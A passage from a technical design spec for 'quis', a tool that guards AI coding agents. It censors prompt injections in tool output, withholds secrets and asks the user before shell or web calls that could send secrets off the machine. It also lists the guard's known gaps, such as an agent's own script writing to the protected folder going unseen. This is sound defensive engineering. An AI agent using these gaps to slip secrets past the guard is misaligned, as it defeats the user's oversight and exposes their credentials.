    is halved, at most 6 times, until only the culprit is left; a deadline or a lost sidecar
    fails the whole request. An older quis (`unknown_op`) gets them one at a time, each with its
    own deadline: none fails, but a burst takes about the gate's round trip times their number.
    A description that can't be judged fails closed: an MCP tool's is replaced by `[withheld by
    Archangel Michael]` (the tool stays listed), a built-in's goes on with its names kept. A
    repeated burst is answered from quis's judgment cache; the mod keeps no text or digest.
    **The catch-up.** Before every prompt, document, judged tool description and tool result,
    and before every tool call's values are restored, the mod reads Claude Code's transcripts
    (`$.session.messages()`, the newest 4,096 rows of each conversation: the main one and every
    subagent's, the caller's included) and reserves the names of the rows its sidecar hasn't
    seen. Events that come together share one catch-up that began after they came (a burst of
    590 descriptions reads the transcripts at most twice). Where it stopped is kept by the ids of
    the rows read (never their text, and never a row: Claude Code's hooks worker has no
    `WeakRef`, and the mod uses neither it nor `FinalizationRegistry`); a row without an id is placed
    after the nearest earlier row with one, and the rows after that one are read again each
    time, so rows that slide through the window, a compaction, a reply that grows in place and a
    row inserted late are all read. Claude Code 2.1.325's rows carry no id, so each catch-up
    reads the whole window. The session is tainted for literals wherever rows may have gone
    unread: an unreadable transcript (`transcript unreadable`) or subagent list (`subagents
    unreadable`), the rows a catch-up stopped at (by an id) slid out of a full window, a full
    window this copy of the mod reads for the first time (a subagent new to it, a reload) or a
    sidecar begins on (`long transcript`). A failed `reserve` fails its event closed.
    **A tool call's own row.** A call with no `tool_use_id` taints (`transcript behind`). A call
    whose row isn't in the transcript yet (Claude Code may record it after the hook; live,
    2.1.325 records it before) is awaited (past 64 awaited, the session taints): when its row
    comes, a name in it, or in the rows before it read for the first time then, that the session
    issued after the call and the catch-up hadn't sent taints; while it is awaited, a later call whose arguments name a
    name issued since taints before its values are restored; a row still missing at the next
    prompt taints there.
    **Later tool uses of the same reply** (request epochs). Claude Code 2.1.325 records one row
    per message (`{role, text, toolResults, toolUses}`, no id). A reply's later tool uses are most
    likely added to its row as they stream (not yet observed live), so a later tool use may be
    recorded only after an earlier one's call was judged, and nothing in an id-less row tells it from the next
    reply. The requests to the model do: the mod's `turn.step` hook notes the marks at each
    conversation's latest request (the main conversation's and each subagent's, at most 256,
    the main one never dropped; marks and counts only, the answer streaming through unchanged).
    A tool call is the reply to its conversation's latest request, so a name in its arguments
    that a tool result issued after that request (the names a judged result holds and its input
    didn't, at most 8,192, past which every issued name counts) is the model's own literal: the
    session is tainted (`name newer than the reply`) before the call's values are restored. The
    call first waits for the tool results being judged at that moment, so a name the sidecar has
    just issued is known to the check. A copy of the mod that has seen no request of that
    conversation (a reload mid-reply) counts every name a result issued since it loaded. Where a
    main tool call comes after a prompt with no request event since, Claude Code doesn't deliver
    `turn.step` (its mods reference documents it from 2.1.290): the check stands aside until one
    comes, rather than tainting every read-then-use. Where rows do carry a reply's
    `message.id`, a block read after an earlier block's call was judged, holding a name issued
    since the reply was first read, taints too (`transcript behind`).
    **The notice.** When a session is tainted for literals, the mod says so once: `quis: real
    values stay out of tool calls from here on (<reason>)`, the reason `placeholder-like text`, `long
    transcript`, `transcript unreadable`, `subagents unreadable`, `transcript behind` or `name
    newer than the reply`; tool calls then get placeholders, not values (or are refused, §4.5), until a session begins
    untainted. **`/quis-selftest`** prints the mod's state, the sidecar's protocol and whether the
    configuration is valid, a fake key judged and restored in a throwaway session, this session's
    counts, and, content-free: `transcript: N rows readable, M with an id` (or `transcript:
    unreadable`); `transcript shape: row {…}; message {…}; blocks {…}; K rows with more than one
    tool use` (field names of at most 32 identifier characters and the kinds of their values, at
    most 24 a level and any others counted as `N other`, block types from a fixed list, else
    `other`); `tool-call rows: K awaited, L
    arrived late, M overdue`; and `model requests: N main, M subagent; K tool calls with no request
    seen`, or `model requests: none delivered after a prompt (late sibling blocks unchecked)`. A
    mod refuses a quis whose sidecar speaks a contract below 4: it blocks prompts and names the
    quis it found and its version. Stated residuals (§4.3, Limits): a reload of the mod between a
    text and its category being learnt; a session that spans the upgrade from an older mod;
    tool-call arguments too large to check, reserved from the next judged event on; the contents
    of images and PDFs, never read; with id-less rows, more than 4,096 rows between two judged
    events of one copy of the mod (not tainted for); where `turn.step` isn't delivered, a later
    tool use of the same reply (the egress guard still asks); a request of up to 64 tool
    descriptions that misses its deadline or loses the sidecar, all of whose MCP descriptions are
    withheld together; `$.session.id()` at a mid-process `/clear`, which may not be the new
    session's (the hooks' `SessionStart` line then says not protected; the begin at the next
    bound event sends the bound id). It fails closed: with no
    sidecar (quis missing, a protocol mismatch, refused by policy, tampered with, or stopped
    again after one restart) prompts are dropped with the reason, tool calls ask
    (`egress_guard: deny` refuses), reminders, context and MCP descriptions are withheld; a
    slow or oversized event fails alone. It stands down when the session is routed through a
    live quis proxy, and with `mod: off`. Where it runs, the hooks' `UserPromptSubmit` (unless
    `require_routing`) and `PostToolUse` leave prompts and tool results to it once its sidecar
    proves, by signature, that it judges their own session. Other installed mods that hook
    `http.fetch` or `process.spawn` can see what it sends. Mods are not documented for Cowork.
  - **Not routed, and no mod:** `SessionStart` warns that the session is not protected. `UserPromptSubmit`
    blocks a prompt that quis would reject, censor or redact (the rejection text; a known phrase alone is none, §3), and one
    with secrets or personal data, by counts and categories only (`on_sensitive: warn` lets
    the latter through with a message); `require_routing` blocks every prompt. `PostToolUse`
    judges tool output as documents (or pages, §5) and censors injections, and a page's HTML
    comments, in place where the output shape is known, and flags them next to the result
    otherwise. Known are MCP tools (the names of fields too), Bash (`stdout`, `stderr`), Read (a
    text, a notebook's cells), Grep and Glob (the content and the files' names), WebFetch (the
    result, its `codeText` and `url`) and WebSearch (texts, and each link's title and address).
    Secrets in tool output are left alone, since a hook keeps no map. Binary data is never touched
    where it is base64 (§5): image, audio and video blocks, base64 sources, payloads beside a
    non-text MIME type or a base64 encoding, resource `blob`s and non-text resource `text`, and Bash
    image output. Other base64 data over 1 MiB is left as it is, with a warning.
    - **A result it can't judge in time is withheld** (2026-12-23): each of its texts becomes
      `[withheld by Archangel Michael]`, and Claude is told that the tool did run and can be run
      again. So it is whatever `fail_mode` says (2026-12-24): whoever writes a result can make it
      slow to judge. A text the engine or the hook itself fails on is withheld too, and so are
      results with an invalid configuration, until it is fixed. When quis is still reading the
      hook's input at the deadline, an MCP result is withheld whole, by its tool's name, which comes
      in first.
    - **A tool quis doesn't know** gets only the warning in both cases: Claude Code (2.1.356, read
      from its program) takes a replacement for a built-in tool only in that tool's own shape.
  - **Routed or not,** `PreToolUse` asks (`egress_guard: deny` refuses, `off` does nothing)
    before a WebFetch, WebSearch, MCP or shell (Bash, PowerShell, Monitor) call that quis put a secret into, or whose
    input carries a value detected as `SECRET`; not for a shell command that stays on this computer (§4.5). It asks too before a
    Bash or Monitor command that takes a file with secrets in it, the environment, a login or a script with a value of this session to another computer (§4.5);
    PowerShell isn't read for that. It never rewrites the input.
    - **Whether quis put one there** (2026-12-26) the hook asks the process that holds the session's values, since a
      password looks like any other word in a command (`quis/src/put_in.rs`): the mod's sidecar over its socket
      (`POST /put-in`), or the proxy under its token (`POST /<token>/_quis/put-in`). The mod hands the call's
      `tool_use_id` along with its arguments. The answer is how many, never which: `2`, `1 allowed` (a lasting yes holds),
      `1 hidden` (a value stands in the address, so the address isn't said), or `unknown` (a new sidecar, an older mod, no
      id) once the session has given out a secret. It is signed as a text of its own, with the nonce, the session, the
      call's id and the answer: by the sidecar's key, or with HMAC-SHA-256 under the proxy's token. `unknown`, no answer and a wrong
      signature ask. The last 4,096 calls are kept.
      The sidecar also looks for what looks like a password or key in the command as it will run, as the hook does: one that the AI made up itself counts with the
      others, by a digest under a key that is made anew for each session, in memory, so that a yes to it can last.
    - **A session that began before quis was updated** (2026-12-27) has the hook of the new quis and the sidecar of the older one. That isn't one that gives no answer: it proves the
      session (`/alive`) and doesn't know the question (404, 405), or it is a proxy that answers for its health, without `put_in`. Then the hook looks for itself,
      as it did before it could ask, promises and keeps no yes, and says once in the session: "This session began before quis was updated. Close Claude Code and
      start it again, so that quis can ask about every password and key." A mod whose sidecar knows these questions says so to the hooks
      (`QUIS_MOD_ANSWERS`), so nothing that sits in its place can pass for an older one.
    - **What a command takes with it** (2026-12-26) the hook finds itself: it alone opens files (`quis/src/taken.rs`). It then asks the same holder
      whether a yes holds for that, and how many of the session's secrets stand in each script it read (`POST /carried`,
      `POST /<token>/_quis/carried`; the texts go along, at most 2 MiB, over the socket or to the proxy on this computer, and aren't kept). The answer
      (`{"known": true, "scripts": [1], "allowed": false, "hidden": false}`) is signed with the question; no yes is promised for a call the holder doesn't know. The holder counts only what the call's own command names.
      Settings that are only loaded ask nobody in a program's session (`claude -p`, the Agent SDK, `dontAsk`). For every other call the hook asks there too, since
      a host may have somebody to ask; its reason is then written for the AI, which reads it where nobody has.
    - **A yes that lasts:** Claude Code's prompt knows only yes and no, and no hook hears the answer. The mod does: a call the
      hook asked about that then ran was allowed. It says so to the sidecar over the sealed connection
      (`ran`), and the yes holds as the prompt said ("Your yes holds for evil.example until this session ends."). A Bash command that failed ran too: its error begins with
      `Exit code 1`, a refusal's with its own words (2.1.356, seen). Another tool's error doesn't tell, so there the yes holds only if the call ended
      without an error, and the prompt says that. Every yes that is kept is said before: in a program's session, where the AI may read it, as "If somebody
      allows it, that holds for … until this session ends." A routed session has no mod and asks each time.
    - **Routed, only the mod's tools get values** (`aam_core::asking::put::restorable`, one list): the proxy used to put them
      into every tool's call, and the hook sees six kinds. For a request that offers `Bash` any other tool keeps its placeholders.

    Whatever `egress_guard` says, it
    asks before a shell command that changes what quis protects: `quis setup` other than `--plan`,
    or a dry run or status check of `quis setup claude-code` (so `--undo` asks too), `quis proxy`,
    `quis update` and `quis uninstall` other than `--plan`, `quis folder off`, `quis activity
    clear`, `quis memory clear`, `quis team join` (not `--plan`), `leave`, `off`, `numbers` and `told`
    (§10), Claude Code's own `claude plugin` command that disables or removes
    quis's plugin, a command that writes into quis's own folder (`~/.config/quis`: the pause marker,
    the config), and quis named or told what to do in a way the hook
    can't read (a variable, a pattern such as `qui?`, a nested shell, `xargs`). For a file tool that
    writes into that folder it asks too. A path counts by where it leads: `//`, `.` and `..`, `~`, `$HOME`,
    braces, variables that the command sets, links, the folder that `XDG_CONFIG_HOME` names, upper and lower
    case on macOS, and the folder that `cd` went to. What only reads there or only names the folder (`git grep`,
    `cp` out of it, a commit message, a text written elsewhere) asks nothing; where the words leave it
    open, it asks. It is a fence: a script of the agent's own that writes there isn't seen. A
    comment or redirection is no argument, so it never makes such a command a dry run. It also
    denies a file write that holds a `[REDACTED]` quis made of that same file (§4.5), told by
    judging the file again; it remembers no marks, so it catches none in another file or a command.
    The launcher starts quis for a file write only when it holds the word, has `quis` in it, or goes by a link
    into that folder, and a write that can't be checked runs.
  - **Unreadable hook input** (Claude Code's format changed) fails closed, visibly, whatever
    `fail_mode` says, since what a text holds can be what makes it unreadable. Not
    routed: a prompt is blocked with the fixes (update quis, or disable the plugin), a tool call
    asks, an MCP tool's result is withheld and another tool's flagged, and
    `SessionStart` says the session is not protected. Half an emoji or a very deep list in the
    input doesn't make it unreadable (§5). Routed: the
    proxy still judges everything, so prompts pass with a notice, `require_routing` or not; a
    tool call still asks.
  - Hooks never obfuscate. A hook's `ask` prompts in `bypassPermissions` mode too (2.1.356, seen in its own window).
- **Codex:** current Codex (0.148) takes its base URL only from the top-level
  `openai_base_url` in the user's `config.toml`, with a ChatGPT login too, so `quis setup codex`
  routes it, not `quis run` (verified offline, 2026-11-14).
  - With a ChatGPT login it compresses request bodies (zstd) unless `[features]
    enable_request_compression = false`; quis refuses a compressed body with 415.
  - It asks for Responses over a WebSocket first; quis answers 426, and Codex falls back to
    HTTPS at once.
  - Remote compaction (v2) goes over `/responses` and is judged; the legacy
    `/responses/compact` is refused (403). Its web search (`/alpha/search`) and image
    generation go through the same base URL and are refused (403), so those tools fail closed.
  - quis reads Codex's own request items (§5) and keys each conversation by its `session-id`,
    so conversations never share a session, and judgment memory remembers each across a
    restarted proxy.
  - Codex sends calls to ChatGPT apps, its plugins and its sign-in to ChatGPT itself, which
    quis does not see; a reply's calls to tools that run off the machine keep their
    placeholders (§4.5), and `quis setup codex --no-apps` turns the apps off.
  - **Asking the person** (2026-12-26, §4.5; `aam-core/src/asking`). Codex's hooks can't ask, but it has a tool that does, and it
    runs what quis hands it. For a request that offers one of Codex's shells (`exec_command`, `shell_command`, `shell`,
    `local_shell`, code mode's `exec`), a call that would send a secret away, or that quis can't read, or a command that takes a file
    that holds secrets by its name, the environment, a login or a script with a secret in it to another computer (§4.5; no file is opened), goes out as:
    1. **a question,** a call to Codex's own `request_user_input` with quis's id (`call_quis_…`). The AI's own call stands in its
       arguments under `quis`, which Codex keeps and ignores, so any quis can put the history right. After a yes quis answers
       Codex's next request itself, with the AI's call out of its memory and the real value in it; after a no, or two minutes without
       an answer, the model reads its own call and what the person said. What a command takes with it beside values stands there too
       (`with`), so that a no holds for it. In every later request quis's call and its answer are
       gone. A no holds for its value until the person writes something. A yes to a quis that was started again meanwhile runs nothing.
    2. **a notice** where nobody can be asked (`codex exec`, a subagent, `deny`; and a Codex that runs since before an update or has no switch, which is
       told to be started again): `echo 'quis did not
       run this command. …'; false`, with arguments of its own and nothing of the AI's. A command that only loads its settings
       (`source .env && curl …`) runs there.
    Known to stay here: `apply_patch`; a plan, a question or another agent's task; a command by `look`, in a folder that a file may be
    written into, with no argument quis doesn't know; and a script that is nothing but such commands, `apply_patch` and `text(…)`
    (`asking/script.rs`), which gets its values beside ChatGPT's apps too. Calls whose value is kept back (§4.5) aren't run either.
    It needs `[features] default_mode_request_user_input = true`, which `quis setup codex` writes, with
    `suppress_unstable_features_warning = true`; `quis setup` and `quis update` add both to an older setup's config, and their plan and steps say so. Seen with the real Codex
    0.148 in its own window, in both ways it runs commands (`ops/ipi/live_codex_ask.py`).
  - Details and what is unverified: `apps/aam/integrations/codex/README.md`.
- **pi:** use the native extension (`@archangelmichael/aam-pi`, §8.2). pi's built-in Anthropic and OpenAI
  providers set an explicit `baseUrl`, so `quis run` could not route them and doesn't start pi (pi 0.87.1, read from
  source, not run: `apps/aam/README.md`).
- `quis pipe -- <cmd…>` — the literal "pipe the prompt through AAM": stdin is judged and fed to
  the command; the command's stdout is restored. Works with `llm`, `ollama run`, `claude -p`,
  `codex exec`, `pi -p`. `--endpoint <label>` says where the command sends its text, as a
  circuit's `target_endpoint` (§5): a wrapped `claude` sends it to Anthropic, so its endpoint is
  always `anthropic` and any other `--endpoint` is refused (exit 11); for any other command the
  label, else unknown. `--model` gives `target_model` (`vendor/model`; a bare model names no
  provider, except for a wrapped `claude`, whose provider is Anthropic), else the wrapped
  `claude`'s own `--model`.
- **`target_endpoint`** (a circuit's input, §5): `quis proxy` and `quis run` give, per request,
  the provider of the upstream they forward to (`anthropic` or `openai` for the first-party
  hosts, else that route's label, else unknown, §7); `quis gateway` the same for its one
  upstream; the Claude Code hook and the mod's sidecar `anthropic`; `quis pipe` `anthropic` for
  a wrapped `claude`, else its `--endpoint`, else unknown. The hosted gate never forwards, so
  there it is always unknown.
- `quis judge` / `quis restore` for scripts. The map crosses process boundaries only when the
  caller explicitly asks (`quis judge --emit-map <fd|path>`); warn that the caller now holds a
  radioactive file.

### 8.2 TypeScript

- `@archangelmichael/aam`: gate-core → `wasm32-unknown-unknown` (a plain `cdylib` with a small C ABI
  and JSON in/out, loaded by a hand-written loader — no wasm-bindgen; the request carries
  `text`, `policy`, `custom_terms`, `names` and `page`, ABI 5 since 2026-12-23), TS session and
  stream restorer passing conformance, config loading in Node.
  - **The engine wasm** (`packages/aam/wasm/aam_engine.wasm`) is committed, so the TypeScript
    packages and the browser extension run without a Rust toolchain, and anyone can rebuild it to
    the same bytes. It is built only by `packages/aam/scripts/build-wasm.sh`, which needs Docker: in
    one digest-pinned image (`rust:1.94.0-slim-trixie`, the toolchain `wasm/rust-toolchain.toml`
    pins, plus the wasm32 target; the digest is in the script and the stamp), with the sources at
    one fixed path, `/src`, since cargo hashes a path dependency's absolute path (gate-core) into
    every crate's `-C metadata` and `--remap-path-prefix` does not reach that hash. Only the stamp's
    input files go in, plus `apps/gate/Cargo.lock` (so shared crates are at the gate's versions);
    every container path is remapped out of the binary. `wasm/aam_engine.wasm.stamp.json` records
    the input hash (file contents and repo-relative paths of gate-core's sources, `build.rs` and
    name lexicon, the wasm crate, its lockfile and toolchain, and the build script), which the
    binary embeds as its build id, the binary's SHA-256, the toolchain and the image; a test
    recomputes it without Rust. `packages/aam/scripts/verify-wasm.sh` rebuilds the engine in a
    temporary copy and fails unless the binary, its stamp and `Cargo.lock` equal the committed ones,
    naming both hashes. The public repository's CI runs it on every change. Each release runs it
    before anything is published, then attaches `aam_engine.wasm`, lists it in `SHA256SUMS` and
    attests its provenance. One platform is canonical, `linux/arm64` (passed to Docker explicitly
    and recorded in the stamp; CI and the release check it on arm64 runners): the bytes are
    identical from any checkout path there, and are not claimed identical across architectures,
    since cargo hashes the build machine's `rustc -vV` `host:` line into the `-C metadata` of build
    scripts and proc-macros, which every dependent crate's `-C metadata` mixes in. Other machines
    emulate arm64 (slowly).
  - **Hybrid mode** (§1, §5, §6; built 2026-10-17, as in quis): `remote.url` with the same keys,
    values and problem wording as §7. `loadAam()` (`@archangelmichael/aam/node`) reads the key from the
    variable `remote.api_key_env` names in the environment it is given (no key: every send is
    blocked, `config.invalid`), syncs the account's terms before anything is judged, and returns
    an `Aam` with a `Hybrid` (the hosted gate and the synced terms). Integrations walk each
    request twice — `request.gather(walk)`, then `walk(request)` — so a request's new cleaned
    texts go to the hosted gate in one request (`/v1/process` or `/v1/process/stream`, in calls of
    at most 64 items and 1 MiB, each bounded by `remote.timeout_ms` plus its size allowance, its
    retries included (§1); at most 4 stream calls in flight per process, `HostedSlots`; no
    redirects), over `node:http` and `node:https` with agents of their own: no ambient proxy,
    and TLS is always verified (`NODE_TLS_REJECT_UNAUTHORIZED` does not apply); a deadline cut
    after the headers is a timeout. Merged judgments are cached per session with `target_model`
    and the last `judging_version`, and failures never are; each `Aam`'s judgment cache has one
    budget, `cacheBytes` (32 MiB, least recently used out, §5), and a `CacheBudget`
    (`cacheBudget`) can bound several `Aam`s' together. An `Aam` given a set
    `remote.url` without a hosted gate blocks every send rather than judging locally only.
    `hybrid.json` runs in full.
- `@archangelmichael/aam-ai-sdk`: middleware for the installed `ai` major (`transformParams`,
  `wrapGenerate`, `wrapStream`). In hybrid mode `target_model` is the call's model: the provider
  id up to its first dot, then the model id (`anthropic.messages` + `claude-opus-5-5` →
  `anthropic/claude-opus-5-5`); a call makes one hosted request. Its `sessionStore` bounds its
  sessions' judgment caches together (`cacheBytesTotal`, 1 GiB by default): past it, the least
  recently used cache's oldest entries go first, never what the cache being filled used in its
  current request.
- `@archangelmichael/aam-pi`: judge on the way out and restore on the way back using pi's extension
  events (pi 1.0.0 lets an extension rewrite replies in-process, so no provider is wrapped). pi
  sends session content to a model outside the normal context path too: `/tree` branch summaries
  and compaction run on judged input and store restored summaries; a context-time rejection
  aborts the turn.
  - **Summaries:** AAM makes them with pi's own summarizers, loaded from the running pi (the
    package specifier only where pi itself answers it, then the package that holds
    `process.argv[1]`'s real path, then `PI_MANAGED_INSTALL_ROOT`'s current release; nothing is
    fetched or looked up from the working directory), with pi's retry settings and the
    provider's timeout and retries. The custom instructions of `/compact`, RPC `compact` and
    `/tree` are judged as typed text in the summary's request, and a rejection cancels it. A
    `/tree` summary's `context_edit` replacements are judged as their target's content. On any
    failure the summary is cancelled with a notice that says why (pi is never left to summarize
    the raw session). Summaries reuse the session's judgments (§5), so a compaction after a long
    session makes no hosted call. Another extension that answers the same events after AAM wins
    in pi (the last result counts), so AAM warns when the stored summary isn't the one it wrote;
    load AAM last.
  - **The status bar:** `🛡` and the share of the texts judged this session that AAM changed or
    stopped (censored, redacted, obfuscated or rejected, by the local engine or, in hybrid mode,
    by the hosted gate), to one decimal place (`🛡 10.5%`; `<0.1%`, `0%`, `>99.9%`, `100%`; `🛡`
    alone before anything is judged). A problem replaces the number, most serious first:
    `🛡 ⚠ config`, `🛡 ⚠ terms not synced`, `🛡 ⚠ engine error`, `🛡 ⚠ gate error` (each until it
    clears). `/aam` prints the breakdown: what the status means, then the summary's counts, one
    a line. Counts only; re-sent history from the cache isn't counted again. aam-pi has no paused
    state.
  - **Asking before a real secret leaves** (§4.5, §7 `egress_guard`): in `tool_call`, after the refusals, through
    `ctx.ui.select` (`blockedKind: "permission"`, the turn's signal), one question at a time. Every tool but pi's own
    `read write edit grep find ls` (told from an extension's tool of the same name by its `sourceInfo`) and
    a call that hands its secret to a protected child and to nobody else: `subagent`, `subagent_workflow`, and
    `subagent_steer` or `subagent_resume` of a run that this session started. One that has pi-subagents run a command
    with the secret (`gate`, `acceptance`) asks: in a workflow's script it is seen in `subagent_launch`, by which pi-subagents
    asks before each child, also long after the reply. So do `share`, another run's id and every other tool of its. `codemode` is asked about as a whole before
    its script runs, and the calls it makes aren't asked about again after a yes: its `store` could carry the value past any
    later look. A `bash` command that takes a file with secrets in it, the environment, a login or a script with this session's values to
    another computer asks as well (§4.5): `aam-pi/src/taken.ts` reads the files, and the engine here judges them, whatever hybrid mode sends. The table of what went into which call is made new at each reply; two calls with one id share it, and one
    without an id has every value of its reply. Without `ctx.hasUI` (`pi -p`, JSON mode), in a subagent and
    under `deny` nobody is asked and the call is blocked. After ten minutes without an answer in RPC mode the call isn't run. A refused call counts as
    `stopped`, `why: secret` (`activity.json`); `/aam` says how often it asked. What the person types after `!` is no tool call.
  - **Judgment memory** (§6, on by default): a resumed pi session judges only what is new,
    locally and on the hosted gate; `input`, `context`, `context_with_system`, compaction and
    `/tree` summaries all look up and remember through `Aam`. A remembered judgment fills the
    in-memory cache, and counts as judged in the `🛡` share (with what it flagged); the summary
    says `N remembered (not judged again)` and ends with what AAM keeps on disk (§6). Records are
    appended off the hot path, after the request. `/aam` adds the memory's
    lines (on or off and why, records loaded, remembered and written, the directory, where the key is and whether `pi.key` was made at this start); `/aam forget` deletes every pi
    session's. pi runs a local quis once per process for the key, and once more for each
    subagent, which loads the extension anew (§6, which quis, how to stop
    it: `QUIS_JUDGMENT_MEMORY_KEYCHAIN=0`, or `judgment_memory.enabled: false`). Not coverable
    (no hook): `/bug`'s optional model-written summary and
  virtual-model routers written as extensions — documented in the package README. In hybrid mode
  `target_model` is pi's current model (`provider/id`); the key and the first sync happen when the
  extension loads; `context` and `context_with_system` make one hosted call, a second only when
  the system messages are new; and a summary with a text that was refused because it could not be
  judged is cancelled.
  - **Counts of its own work** (§6, on by default for pi's own load of the extension): one live file
    per pi process, `tool` `pi`, for `quis activity` and quis's desktop app. Subagents in the same
    process count into the same files; a background one has files of its own.
  - **Subagents** (pi-subagents 0.82.0 or later): protection follows the session, not the
    folder. At every session start aam-pi registers its subagent entry (`dist/subagent.js`, the
    same extension in its subagent role) for the session with pi-subagents'
    `registerRequiredChildExtensions`, with `requireForAllRunners`, and drops it when the session
    ends. `/aam` ends with whether the session's subagents are protected.
    - **What loads it:** every native child of the session: foreground and background, parallel
      runs, chains and workflows, and nested children (they inherit the requirement).
      pi-subagents keeps the requirement with a run, for its resumes. A child gets the parent's
      environment, so the same configuration, hosted key and judgment-memory store; it keeps its
      own conversation there and reads its parent's, as a fork does.
    - **Refused before it starts:** a runner that can't load aam-pi (an external CLI,
      `claude-code` included, an external job, another machine), a child that can't load the
      entry, and a child it can't protect (an invalid configuration, a missing hosted key: the
      subagent role's `session_start` throws, and the parent's tool result says why). An engine
      that fails to load doesn't refuse the child; `fail_mode` decides its every send (§5).
    - **Another host's snapshot:** pi-subagents keeps one per session, and its API refuses a
      second host. When another host's snapshot is already there (billion-context writes its own
      into pi-subagents' map, first wins), aam-pi composes: that host's entries unchanged, then
      aam-pi's, and the other host's snapshot back when the session ends if the map still holds
      aam-pi's. This writes pi-subagents' internal map
      (`Symbol.for("pi-subagents.required-child-extensions.v1")`, version 1 only; another version
      fails the registration). When aam-pi registers first, a first-wins host yields and its
      extension isn't in the children, so load such a host ahead of aam-pi: pi loads `-e`
      extensions first, in the order given, then its installed packages, and drops a package's
      copy of a file already loaded.
    - **Installed as a package too:** a background child also loads pi's installed packages; the
      package's copy stands aside in a session the subagent entry protects, so each text is
      judged once.
    - **A failed registration** (pi-subagents below 0.82.0 or of no readable version, a map of
      another version, a `subagent` tool from another extension, a caller-built extension that
      didn't ask): the session's start says so, and aam-pi blocks every tool of pi-subagents'
      but those known to start nothing (a list, each read in 0.91.0's source), so one that a later version adds is
      blocked, not forgotten. Not covered then: pi-subagents' commands that start a child
      (`/run`, `/prompt-workflow`, `/subagents-refine`), scheduled runs and RPC launches, which
      pass no tool call.
    - **Placeholders:** a child's are literals to the parent: reserved (the parent numbers past
      them) and never restored, so a child's output, live or partial, can show them. A reply that
      creates a schedule (`subagent_schedule` with `op: "create"`; before 0.91 `subagent` with
      `action: "schedule.create"`) is not restored at all,
      and aam-pi warns: pi-subagents writes the schedule into the project folder
      (`.pi/subagents/schedules/<id>/schedule.json`), where it can be committed, and a
      placeholder's value lives only in this session's memory.
    - **Real values on disk:** pi-subagents writes children's tasks and outputs, with the real
      values, to its own files: run records (by default `$TMPDIR/pi-subagents-uid-<uid>/`),
      artifacts, mission files (`~/.pi/agent/missions/`) and the children's sessions.
    - **Not covered:** pi-subagents' watchdog and its permission arbiter, which call a model
      from the parent directly (both off by default). A pi started without aam-pi registers
      nothing, and its children are unprotected.
- `apps/aam-browser`: content scripts for chatgpt.com and claude.ai behind per-site adapters.
  Intercept submit, judge with the WASM engine hosted in the extension background (both sites'
  page CSPs block `WebAssembly.compile` in content scripts; the session and maps stay in the
  tab), replace the composer text, then submit; on reject, block the submit with an inline
  notice. Restore placeholders in the rendered assistant text (visual restore). One in-memory
  session per tab; a popup shows counts. It protects the text typed into the message box only
  — not attachments, voice, or long pastes the site turns into attachments. **Local-only:** the
  extension asks for no permissions and sends nothing of its own, so it has no hybrid mode. It
  builds its configuration from defaults only (no file, no environment, so `remote.url` is
  always null), and the HTTP client exists only in `@archangelmichael/aam/node`.

  Expect site DOM changes to break adapters. Keep them small, with explicit send keys, and
  test them against saved fixtures made from real pages by
  `apps/aam-browser/scripts/sanitize-fixture.mjs`, which keeps attribute values and names only
  by allowlist (structural values, standard attribute names, the adapter's own selectors, known
  UI words, fake ids), turns all text into same-length placeholders, and refuses to write
  anything else.

  An adapter self-test runs as the page changes and before every send. It reports, per
  selector group, which of its own selectors matched, with match counts, kinds and booleans,
  never page text or counts of the user's prompts. The composer (exactly one match), the send
  button and the insert-text path are required; the conversation root, user messages,
  conversation id and engine are optional.
  - **When a required group fails:** the page fails closed. Sends from the message box, and
    every send from an editor the adapter doesn't recognise, are held back. A banner says the
    page is not protected, and the toolbar badge (`action.setBadgeText`, no permission) shows
    a red `!`.
  - **After the editor refuses a rewrite:** only prompts that need one are held.
  - **When a group is pending** (no editor on the page, or a reply still streaming): no banner
    and no badge, but the same sends are blocked.

  The popup copies diagnostics with a pinned key set: extension, adapter and browser versions, the OS, the protection state, the engine's health (failures by kind and compile time) and the self-test results (which of the adapter's selectors matched, how many elements and
  of what kind, and yes/no flags), never page text, prompts, placeholders, conversation ids or
  counts of the user's prompts. With no telemetry, a site change is noticed only at the
  banner, the badge or a person's live check (the extension README has the runbook).

### 8.3 Python

- `archangel_aam` via maturin + PyO3: `judge(text, policy_id)`, pure-Python session and stream
  restorer passing conformance. `Pipeline.prepare_text(text, "page")` judges a page (§5); none of
  the integrations below names one yet.
- **LiteLLM:** a `CustomGuardrail` — pre-call (judge/obfuscate per §5), post-call (restore),
  and the streaming iterator hook (restore chunks); a `litellm_config.yaml` snippet for
  an existing LiteLLM deployment. LiteLLM keeps several copies of each request for logging — every
  one must be pointed at what AAM let through, on success and on every error path; a guardrail that
  fails to start must stay loaded and reject (`config.invalid`), because LiteLLM otherwise serves
  traffic without it; `/v1/completions` rejections are synthesized completions (its error path logs
  the raw body). One API key is one trust domain: sessions are namespaced by the authenticated key
  and end user, and never shared without auth.
- **Judgment caches:** one per pipeline within `cache_bytes` (32 MiB, §5); a `PipelineStore`
  (LiteLLM, Open WebUI) bounds its conversations' caches together (`cache_bytes_total`, 1 GiB by
  default; the least recently used conversations' oldest judgments go first, a busy
  conversation is skipped, never waited for). `judgment_memory` is parsed and checked (§7), and
  no store is kept yet.
- **Open WebUI:** a single-file Filter function — `inlet` judges, `stream` restores deltas,
  `outlet` restores the final message; frontmatter `requirements:`; sessions keyed by chat id,
  in memory.
- **Circuitry:** wrap Circuitry's model-adapter seam so every call passes through AAM (AAM
  wraps the adapter). Ships in this repo; no edits to Circuitry itself.
- **Hybrid mode** (§1, §5, §6), as in quis: with `remote.url` set, `archangel_aam` judges
  locally, then sends each request's new locally cleaned text — never an original the engine
  replaced, a map, a custom term's value, a header, a path or the key — to the hosted gate in one
  call (`/v1/process`, or `/v1/process/stream` for several), with the role's built-in policy and
  `target_model`; the stricter verdict wins and restore stays local. `Pipeline.from_config` and
  the three integrations attach it (`hybrid.attach`); several `prepare_*` calls are one request
  inside `Pipeline.prepare_request(build, target_model=…)` (a gather pass first). A library
  user who makes separate `prepare_*` calls gets one hosted call per call with new text. The
  transport is the standard library's `http.client`: no redirects, no proxy variables, calls of
  at most 64 items and 1 MiB, each bounded as a whole by `remote.timeout_ms` plus its size
  allowance, its retries included (§1), at most 4 stream calls in flight per process (`Slots`),
  enforced by a watchdog that shuts the socket at the
  deadline (not a DNS lookup, which comes before there is a socket; no client's timeout
  interrupts one). TLS uses the system store (`ssl.create_default_context()`). The key is the
  variable `remote.api_key_env` names in the environment the config is loaded from (the Python
  package does not read `quis login`'s stored key), held in a `Secret` (never in `repr`,
  `dataclasses.asdict` or `pickle`); without one, or with a key that may not sync under
